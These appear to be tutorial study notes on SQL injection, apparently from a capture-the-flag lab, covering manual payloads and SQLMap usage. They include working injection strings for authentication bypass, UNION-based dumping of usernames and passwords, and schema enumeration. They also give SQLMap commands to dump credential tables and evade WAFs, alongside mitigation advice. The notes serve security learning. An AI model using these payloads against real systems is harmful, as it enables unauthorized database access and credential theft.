# 📌 **1. SQL Injection (SQLi)**

---

## 🏛 **Introduction**

**SQL Injection (SQLi)** is one of the **most critical** and **widely exploited** web vulnerabilities. It occurs when **untrusted user input is concatenated into SQL queries**, allowing an attacker to **manipulate, modify, or extract data** from the database.

---

## 🖥 **1️⃣ Understanding Databases**

A **database** is a structured collection of data, allowing easy **storage, modification, and retrieval**. Websites use databases to **store and manage user information**, such as:

✔ **User credentials** (login, password)  
✔ **Product listings** (e.g., e-commerce platforms)  
✔ **Financial transactions** (e.g., banking systems)

### **🔹 How Websites Interact with Databases**

Websites interact with databases via **SQL queries** using **Database Management Systems (DBMS)** like:

- **MySQL** (Open-source, used in WordPress, Joomla)
- **PostgreSQL** (Advanced, used in security-critical applications)
- **SQLite** (Lightweight, commonly used in mobile apps)
- **Microsoft SQL Server** (Enterprise-grade, used in corporate applications)

✅ **Example: Retrieving User Data** A login form typically **queries** the database as follows:

```sql
SELECT * FROM users WHERE username = 'admin' AND password = 'password';
```

If **valid**, the user is granted access.

---

## 🎯 **2️⃣ How SQL Injection Works**

An **SQL Injection attack** occurs when an attacker **injects malicious SQL code** into input fields, manipulating queries.

### **🔹 Vulnerable Query**

```sql
SELECT * FROM users WHERE username = 'user' AND password = 'pass';
```

✔ If a user enters:

```sql
' OR '1'='1
```

The **query becomes:**

```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = '';
```

✅ **This always returns TRUE, bypassing authentication.**

---

## 🛠 **3️⃣ Types of SQL Injection**

### **🔹 1. Union-Based SQL Injection**

- Uses **`UNION`** to **combine** results from multiple queries.
- **Example payload:**
    
    ```sql
    ' UNION SELECT username, password FROM users; --
    ```
    
- Returns **all usernames and passwords**.

---

### **🔹 2. Error-Based SQL Injection**

- Forces the database to **display error messages** revealing information.
- **Example payload:**
    
    ```sql
    ' AND 1=CONVERT(int, (SELECT @@version)) --
    ```
    
- The **database error reveals SQL version**.

---

### **🔹 3. Boolean-Based SQL Injection**

- Uses **TRUE/FALSE conditions** to infer database responses.
- **Example payload:**
    
    ```sql
    ' AND 1=1 --   (Valid query)
    ' AND 1=2 --   (Invalid query)
    ```
    
- The difference in **response times or error messages** confirms a vulnerability.

---

### **🔹 4. Time-Based SQL Injection**

- Uses **`SLEEP()`** function to detect vulnerabilities.
- **Example payload:**
    
```sql
    ' OR IF(1=1, SLEEP(5), 0) --
```
    
- If the **server delays**, it's **vulnerable**.

---

### **🔹 5. Blind SQL Injection**

- No error messages, but **inferential techniques** work.
- **Example payload:**
    
```sql
    ' AND ASCII(SUBSTRING((SELECT database()),1,1))=100 --
```
    
- **Slow responses confirm database details**.

---

## 🔐 **4️⃣ SQL Injection Mitigation**

✔ **Use Prepared Statements:**

```php
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $user, $pass);
```

✔ **Input Validation:**

- Restrict **special characters** like `'`, `--`, `;`, etc.

✔ **Least Privilege Principle:**

- Restrict database users **only to necessary actions**.

✔ **Web Application Firewalls (WAFs):**

- Detect and block **malicious SQL payloads**.

---

## 🔑 **Key Takeaways**

✔ **SQL Injection allows attackers to manipulate databases**.  
✔ **Common attack vectors include UNION, Boolean-based, and Time-based SQLi**.  
✔ **Mitigation techniques include parameterized queries, input validation, and least privilege enforcement**.

🚀 **Next Steps:** Learn **SQLi exploitation** using **tools like SQLMap!**

---
# 📌 **2. SQL Injection Exploitation**

---

## 🏛 **1️⃣ Understanding SQL Queries in Web Applications**

When you **log in** to a website or **search for data**, the application sends **SQL queries** to interact with the **database**.

### **🔹 Example: Normal Login Query**

If a user logs in with:

✅ **Username:** `John`  
✅ **Password:** `Un@detectable444`

The **SQL query** executed in the backend:

```sql
SELECT * FROM users WHERE username = 'John' AND password = 'Un@detectable444';
```

✔ If **correct**, the user is granted access.  
❌ If **wrong**, the login fails.

---

## 🎯 **2️⃣ Exploiting SQL Injection**

An **SQL Injection attack** occurs when **user input is improperly sanitized**, allowing attackers to **inject malicious SQL code**.

### **🔹 Exploiting Authentication Bypass**

If the login form is **vulnerable**, an attacker can input:

✅ **Username:** `John`  
✅ **Password:** `abc' OR 1=1;-- -`

🔍 **How the SQL Query Changes:**

```sql
SELECT * FROM users WHERE username = 'John' AND password = 'abc' OR 1=1;-- -';
```

✔ The **OR 1=1** condition is **always TRUE**, so authentication is bypassed!  
✔ The **`-- -`** comments out the rest of the query.

---

## ⚡ **3️⃣ Real-World Exploitation Examples**

### **🔹 1. Retrieving All User Data**

If an attacker can **modify input fields**, they can extract **all records**:

```sql
' UNION SELECT username, password FROM users; --
```

✔ **Returns all usernames and passwords.**

---

### **🔹 2. Extracting Database Information**

#### **📝 Getting Database Version**

```sql
' UNION SELECT @@version; --
```

✔ Reveals **database version**.

#### **📂 Getting Current Database Name**

```sql
' UNION SELECT database(); --
```

✔ Reveals **current database name**.

---

### **🔹 3. Extracting Tables & Columns**

#### **📋 Listing Tables**

```sql
' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database(); --
```

✔ Lists **all tables** in the current database.

#### **📄 Listing Column Names**

```sql
' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'; --
```

✔ Lists **all columns** from the `users` table.

---

## 🔐 **4️⃣ Preventing SQL Injection**

✔ **Use Prepared Statements (Parameterized Queries)**

```php
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $user, $pass);
$stmt->execute();
```

✔ **Implement Input Validation**

- Block **dangerous characters** (`'`, `--`, `;`, `"`).
- Restrict **numeric fields** to numbers only.

✔ **Use Least Privilege Principle**

- Ensure database users have **only necessary permissions**.

✔ **Deploy Web Application Firewalls (WAF)**

- Block **SQL injection attempts** automatically.

---

## 🔑 **Key Takeaways**

✔ **SQL Injection allows attackers to manipulate queries and extract sensitive data.**  
✔ **Common exploits include authentication bypass, data extraction, and database enumeration.**  
✔ **Mitigation techniques include prepared statements, input validation, and least privilege enforcement.**

🚀 **Next Steps:** Explore **SQLMap** for automated SQL Injection testing!

---

# 📌 **3. SQL Injection with SQLMap**

---

## 🏛 **1️⃣ Introduction to SQLMap**

🔹 **SQLMap** is an **automated SQL injection tool** that helps identify and exploit **SQL vulnerabilities** in web applications.  
🔹 It **automates** the process of discovering and exploiting **SQL injection** without needing manual SQL queries.

✔ **Common Uses:**

- Detecting **SQL Injection vulnerabilities**.
- Extracting **database names, tables, and records**.
- Performing **privilege escalation** via SQL injection.
- Bypassing **authentication**.

🔧 **Basic Syntax:**

```bash
sqlmap -u "http://target.com/page.php?id=1" --dbs
```

✔ `-u` → Target URL  
✔ `--dbs` → Extracts all **database names**

---

## 🔍 **2️⃣ Identifying SQL Injection Vulnerabilities**

### **🔹 Testing a GET-based Parameter**

If a website has a **search function** that uses a parameter:

```http
http://sqlmaptesting.thm/search?cat=1
```

You can check for SQL injection vulnerabilities using:

```bash
sqlmap -u "http://sqlmaptesting.thm/search?cat=1"
```

✔ **SQLMap will test different SQL Injection techniques**, such as:

- **Boolean-based blind**
- **Error-based**
- **Time-based blind**
- **UNION query-based**
- **Stacked queries**

🔍 If SQLMap detects an **SQL Injection vulnerability**, it will prompt you to **continue with the exploitation**.

---

## 📂 **3️⃣ Extracting Database Information**

### **🔹 Getting Database Names**

Once an SQL injection vulnerability is confirmed, you can list the **available databases**:

```bash
sqlmap -u "http://sqlmaptesting.thm/search?cat=1" --dbs
```

✔ Displays all **database names**.

---

### **🔹 Getting Table Names**

After identifying a database (e.g., `users`), **list all its tables**:

```bash
sqlmap -u "http://sqlmaptesting.thm/search?cat=1" -D users --tables
```

✔ Lists **all tables** in the `users` database.

---

### **🔹 Extracting Data from a Table**

If there's a table called **thomas**, dump its **records**:

```bash
sqlmap -u "http://sqlmaptesting.thm/search?cat=1" -D users -T thomas --dump
```

✔ Extracts **all rows and columns** from the `thomas` table.

---

## 📨 **4️⃣ SQL Injection via POST Requests**

💡 **Some applications use POST requests instead of GET parameters** (e.g., login forms).

### **🔹 Capturing a POST Request**

To **capture a POST request**, intercept it using **Burp Suite** and save it in a file (e.g., `login.txt`):

```
POST /login HTTP/1.1
Host: sqlmaptesting.thm
Content-Type: application/x-www-form-urlencoded

username=admin&password=123456
```

### **🔹 Using SQLMap on a Captured Request**

```bash
sqlmap -r login.txt --dbs
```

✔ `-r login.txt` → Uses the **captured request** as input.  
✔ `--dbs` → Extracts **databases** from the vulnerable login request.

---

## 🚀 **5️⃣ Advanced SQLMap Features**

### **🔹 Dump Specific Columns**

```bash
sqlmap -u "http://sqlmaptesting.thm/search?cat=1" -D users -T thomas -C username,password --dump
```

✔ Dumps only **username** and **password** columns.

---

### **🔹 Bypassing WAF (Web Application Firewall)**

If a WAF is blocking SQLMap, try:

```bash
sqlmap -u "http://sqlmaptesting.thm/search?cat=1" --tamper=space2comment
```

✔ `--tamper=space2comment` **obfuscates SQL queries** to bypass filters.

---

## 🔐 **6️⃣ Preventing SQL Injection**

✔ **Use Prepared Statements (Parameterized Queries)**

```php
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $user, $pass);
$stmt->execute();
```

✔ **Implement Strong Input Validation** ✔ **Use Least Privilege for Database Users** ✔ **Deploy Web Application Firewalls (WAFs)**

---

## 🔑 **Key Takeaways**

✔ **SQLMap automates SQL Injection detection & exploitation**.  
✔ **Common SQLMap flags**:

- `--dbs` → Lists **databases**.
- `--tables` → Lists **tables**.
- `--dump` → Extracts **table records**.  
    ✔ **Can test both GET and POST requests**.  
    ✔ **Prevention**: Use **prepared statements, input validation, and WAFs**.

🚀 **Next Steps**: Try **SQLMap on a test environment** like DVWA!